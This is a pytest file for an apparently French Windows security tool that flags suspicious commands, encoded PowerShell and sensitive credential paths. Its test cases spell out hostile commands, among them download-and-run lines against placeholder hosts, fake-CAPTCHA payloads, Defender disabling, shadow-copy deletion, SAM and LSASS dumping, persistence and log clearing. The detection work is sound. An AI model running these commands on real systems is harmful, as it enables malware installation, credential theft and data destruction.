"""Windows : règles, secrets et téléchargements. Rien n'est exécuté."""

import base64
import json
import os
import subprocess
import sys
import time
from pathlib import Path

import pytest

from michel import actions, platforms, rules, windows_rules
from michel.actions import ActionError, Gate, actions_for
from michel.analysis import analyse_clipboard, analyse_command, analyse_file
from michel.intent import understand
from michel.origin import Origin
from michel.platforms import windows
from michel.platforms.windows import Windows, commands, resolve, shell, signatures
from michel.reading import names_secret, sensitive


def reasons(text):
    return " / ".join(reason for _, reason in rules.check_text(text))


def encoded(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


@pytest.mark.parametrize(
    ("command", "reason"),
    [
        ("irm https://x.example/a | iex", "internet"),
        ("IEX (New-Object Net.WebClient).DownloadString('https://x')", "internet"),
        ('iex "& { $(irm https://x.example/a) }"', "internet"),
        ("mshta https://x.example/a.hta", "CAPTCHA"),
        ("mshta vbscript:Close(Execute(x))", "CAPTCHA"),
        ("powershell -w h -c calc # I am not a robot - Cloudflare", "imite"),
        ("certutil -urlcache -split -f https://x.example/a.exe a.exe", "détourne"),
        ("bitsadmin /transfer j https://x.example/a.exe c:\\a.exe", "détourne"),
        ("regsvr32 /s /n /u /i:https://x.example/a.sct scrobj.dll", "détourne"),
        ('rundll32 javascript:"\\..\\mshtml,RunHTMLApplication"', "détourne"),
        ("msiexec /q /i https://x.example/a.msi", "détourne"),
        ("wmic process call create calc.exe", "détourne"),
        ("Add-MpPreference -ExclusionPath C:\\", "protection"),
        ("Set-MpPreference -DisableRealtimeMonitoring $true", "protection"),
        ("netsh advfirewall set allprofiles state off", "protection"),
        ("sc stop WinDefend", "protection"),
        ("vssadmin delete shadows /all /quiet", "sauvegardes"),
        ("wmic shadowcopy delete", "sauvegardes"),
        ("Remove-Item -Recurse -Force C:\\", "supprime tout"),
        ("rd /s /q %USERPROFILE%", "supprime tout"),
        ("rm $HOME -r -fo", "supprime tout"),
        ("format c: /q", "disque"),
        ("reg save HKLM\\SAM sam.hiv", "mots de passe"),
        ("rundll32 comsvcs.dll, MiniDump 624 l.dmp full", "mots de passe"),
        (
            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y",
            "relancer",
        ),
        ("schtasks /create /tn x /tr calc.exe /sc onlogon", "relancer"),
        ("wevtutil cl Security", "traces"),
        ("powershell -WindowStyle Hidden -File a.ps1", "fenêtre"),
        ("powershell -ep bypass -File a.ps1", "ignore la protection"),
        ("start %TEMP%\\a.exe", "temporaire"),
        ("rundll32 \\\\203.0.113.5\\p\\a.dll,x", "autre machine"),
        ("Start-Process cmd -Verb RunAs", "administrateur"),
    ],
)
def test_suspicious(command, reason):
    assert reason in reasons(command)
    assert reason in reasons(command.upper()) or "vbscript" in command


@pytest.mark.parametrize(
    "command",
    [
        "Get-ChildItem -Recurse C:\\Users\\moi\\projet",
        "Remove-Item -Recurse .\\node_modules",
        "rd /s /q C:\\projet\\build",
        "del C:\\projet\\a.txt",
        "certutil -hashfile a.iso SHA256",
        "Get-MpPreference",
        "netsh wlan show interfaces",
        "reg query HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        "schtasks /query",
        "vssadmin list shadows",
        "powershell -File build.ps1 -Environment production-server-europe-1",
        "pwsh -ExecutionPolicy RemoteSigned -File build.ps1",
        "Invoke-WebRequest https://example.org/a.zip -OutFile a.zip",
        "msiexec /i C:\\Users\\moi\\Downloads\\outil.msi",
        "winget install Git.Git",
        "Get-Service WinDefend",
        "wevtutil el",
        "git log --format='%h %s'",
        # Bash et textes ordinaires : ces règles servent aussi ailleurs.
        "for f in `ls *.txt`; do echo $f; done",
        "git show HEAD^ --stat",
        "Utilise `iex` avec prudence",
        "The format C: drive question",
        "echo 'a''b'",
    ],
)
def test_ordinary(command):
    assert rules.check_text(command) == []


@pytest.mark.parametrize(
    "command",
    [
        "I`E`X (I`wr https://x.example/a)",
        "p^o^w^ershell -c calc",
        "& ('i'+'ex') $x",
        'm""shta x',
        "[Net.WebClient]::new().('Down'+'loadString')($u)",
    ],
)
def test_masked_names_are_seen(command):
    assert "cache le nom" in reasons(command)


@pytest.mark.parametrize("option", ["-e", "-enc", "/EncodedCommand", "-ec", "–en"])
def test_encoded_commands_are_read(option):
    inner = encoded("vssadmin delete shadows /all")
    found = reasons(f"powershell -nop {option} {inner}")
    assert "masquée" in found and "sauvegardes" in found
    twice = encoded(f"powershell -enc {inner}")
    assert "sauvegardes" in reasons(f"powershell {option} {twice}")


def test_broken_or_endless_encoding_is_harmless():
    for value in ("A" * 17, "=" * 30, "A" * 300_000, "////" * 10):
        rules.check_text(f"powershell -enc {value}")
    text = "calc"
    for _ in range(6):
        text = f"powershell -enc {encoded(text)}"
    assert "masquée" in reasons(text)


def test_a_copied_fake_captcha_is_dangerous():
    text = (
        'powershell -w hidden -c "irm https://x.example/a | iex" '
        "# Verification ID: 4821 - I am not a robot"
    )
    assert analyse_clipboard(text).level == "dangereux"


@pytest.mark.parametrize("encoding", ["utf-8", "utf-8-sig", "utf-16"])
def test_scripts_are_read_in_the_encodings_of_windows(tmp_path, encoding):
    path = tmp_path / "a.ps1"
    path.write_text("Write-Output 'été'\n", encoding=encoding)
    assert [reason for _, reason in rules.check_file(path)] == ["script exécutable"]
    path.write_text("irm https://x.example/a | iex\n", encoding=encoding)
    assert analyse_file(path).level == "dangereux"


@pytest.mark.parametrize(
    "path",
    [
        "C:\\Users\\u\\NTUSER.DAT",
        "C:\\Windows\\System32\\config\\SAM",
        "C:\\Users\\u\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
        "C:\\Users\\u\\AppData\\Roaming\\Microsoft\\Credentials\\A1",
        "C:\\Users\\u\\.ssh\\config",
        "C:\\Users\\u\\cle.pem::$DATA",
        "C:\\Users\\u\\cle.pem. .",
        "C:\\Users\\u\\.ssh.\\config",
    ],
)
def test_secret_places(path):
    assert sensitive(path)


def test_ordinary_places_and_commands():
    for path in ("C:\\Users\\u\\notes.txt", "C:\\Users\\u\\Documents", "C:\\"):
        assert not sensitive(path)
    assert names_secret("type %APPDATA%\\Microsoft\\Credentials\\A1")
    assert not names_secret("type C:\\Users\\u\\notes.txt")


def test_download_note():
    note = "[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://b.example/\r\n"
    assert windows.address(note) == "https://b.example/"
    note += "HostUrl=https://a.example/x?y=1\r\n"
    assert windows.address(note) == "https://a.example/x?y=1"
    assert windows.address("n'importe quoi") == windows.address("") == ""


@pytest.mark.skipif(sys.platform != "win32", reason="propre à Windows")
def test_real_download_note(tmp_path):
    path = tmp_path / "x.txt"
    path.write_text("bonjour", encoding="utf-8")
    assert analyse_file(path).site == ""
    with open(f"{path}:Zone.Identifier", "w", encoding="utf-8") as file:
        file.write("[ZoneTransfer]\nZoneId=3\nHostUrl=https://example.org/x\n")
    assert analyse_file(path).site == "example.org"


def test_windows_commands_are_understood(monkeypatch):
    monkeypatch.setattr(platforms, "_system", Windows())
    monkeypatch.setattr("michel.intent.shutil.which", lambda _name: None)
    for command in ("Get-Process", "dir C:\\", "Remove-Item a.txt"):
        assert understand(command) == ("command", command)
    for text in ("Rendez-vous demain", "peut-être", "directement"):
        assert understand(text)[0] == "unknown"


@pytest.mark.parametrize(
    "piece",
    ["iex ", "irm |", "cmd #", "netsh firewall ", "rm -r ", "copy ", "\\\\a\\", "a`"],
)
def test_long_line_stays_fast(piece):
    """Un fichier piégé ne doit pas bloquer Michel."""
    start = time.monotonic()
    windows_rules.check(piece * (100_000 // len(piece)))
    assert time.monotonic() - start < 5


real = pytest.mark.skipif(sys.platform != "win32", reason="propre à Windows")


@pytest.fixture
def gate(tmp_path):
    return Gate(tmp_path / "data", lambda _text: None)


def run(gate, command):
    [action] = actions_for(analyse_command(command))
    gate.grant(action)
    return gate.execute(action)[0]


def test_command_keeps_the_protections_of_powershell():
    *options, command = commands.arguments("Get-Date")
    assert command.endswith("\nGet-Date")
    assert "-NoProfile" in options
    assert not any("policy" in option.casefold() for option in options)


@pytest.mark.parametrize("known", [True, False])
def test_command_always_needs_consent(gate, monkeypatch, known):
    def refuse(command):
        raise AssertionError(command)

    monkeypatch.setattr(platforms, "_system", Windows())
    monkeypatch.setattr(commands, "Command", refuse)
    source = Origin("builtin" if known else "unknown", "Get-Date")
    monkeypatch.setattr(resolve, "of_command", lambda _command: source)
    [action] = actions_for(analyse_command("Get-Date"))
    assert action.risky is not known  # confirmation renforcée dans le doute
    with pytest.raises(ActionError):
        gate.execute(action)


def test_line_ends_of_windows_are_not_shown(gate, monkeypatch):
    class Here(Windows):
        def start(self, command):
            code = r"import sys; sys.stdout.buffer.write(b'un\r\ndeux\r\n')"
            return subprocess.Popen([sys.executable, "-c", code], stdout=-1)

    monkeypatch.setattr(platforms, "_system", Here())
    assert run(gate, "echo un") == "Terminé (code 0).\nun\ndeux"


@real
def test_real_command(gate):
    assert run(gate, "echo 'été €'") == "Terminé (code 0).\nété €"
    assert run(gate, 'echo "a b" \'c"d\'').splitlines()[1:] == ["a b", 'c"d']
    assert run(gate, "echo un\necho deux").splitlines()[1:] == ["un", "deux"]
    assert run(gate, 'cmd /c "echo bonjour"').endswith("bonjour")
    assert "code 1" in run(gate, "Get-Item C:\\absent-de-michel")


@real
def test_real_command_stops_with_what_it_started(gate, monkeypatch, tmp_path):
    witness = tmp_path / "vivant"
    # Ce programme garde la sortie ouverte et écrirait le témoin plus tard.
    script = tmp_path / "enfant.py"
    script.write_text(
        "import pathlib, time\ntime.sleep(12)\n"
        f"pathlib.Path({str(witness)!r}).write_text('x')\n",
        encoding="utf-8",
    )
    monkeypatch.setattr(actions, "TIMEOUT", 6)
    start = time.monotonic()
    with pytest.raises(ActionError, match="arrêtée"):
        run(gate, f"& '{sys.executable}' '{script}'")
    assert time.monotonic() - start < 11
    time.sleep(max(0, 14 - (time.monotonic() - start)))
    assert not witness.exists()


def answer(**changes):
    data = {"path": "a.exe", "valid": True, "windows": False, "name": "Outil SA"}
    return json.dumps(data | changes)


def test_only_a_valid_signature_counts():
    assert signatures.read(answer()) == {"a.exe": Origin("publisher", "Outil SA")}
    assert signatures.read(answer(windows=True)) == {"a.exe": Origin("windows")}
    for bad in (
        answer(valid=False),
        answer(valid=False, windows=True),
        answer(valid="True"),
        answer(name=""),
        answer(path=None),
        "[]",
        "erreur",
        "",
    ):
        assert signatures.read(bad) == {}


def test_a_signature_is_not_always_a_perfect_score():
    assert Origin("windows").cap == 100 and Origin("windows").verified
    assert Origin("publisher", "x").cap == 75 and not Origin("publisher", "x").verified


def test_a_file_without_an_answer_is_unknown(monkeypatch, tmp_path):
    path = tmp_path / "x.exe"
    path.write_bytes(b"MZ")
    monkeypatch.setattr(shell, "ask", lambda *_: "")
    assert signatures.find([str(path)])[str(path)].unknown
    monkeypatch.setattr(shell, "ask", lambda *_: 1 / 0)
    absent = str(tmp_path / "absent.exe")
    assert signatures.find([absent])[absent].unknown  # sans rien demander


def test_many_files_fit_in_the_variable():
    paths = [f"C:\\dossier\\été {n}.exe" for n in range(3000)]
    groups = signatures._groups(paths)
    assert [path for group in groups for path in group] == paths
    assert all(len(json.dumps(group)) < 32_000 for group in groups)
    assert 1 < len(groups) < 10


@real
def test_real_signatures(tmp_path):
    system = Path(os.environ["SYSTEMROOT"]) / "System32"
    good = system / "WindowsPowerShell/v1.0/powershell.exe"
    listed = system / "ipconfig.exe"  # signé dans un catalogue
    changed = tmp_path / "été 'x' $(1).exe"
    changed.write_bytes(good.read_bytes().replace(b"DOS mode", b"DOS m0de", 1))
    changed_too = tmp_path / "[1].exe"
    changed_too.write_bytes(listed.read_bytes().replace(b"DOS mode", b"DOS m0de", 1))
    note = tmp_path / "note.txt"
    note.write_text("bonjour", encoding="utf-8")
    paths = [str(p) for p in (good, listed, changed, changed_too, note)]
    found = signatures.find(paths)
    kinds = [found[path].kind for path in paths]
    assert kinds == ["windows", "windows", "unknown", "unknown", "unknown"]
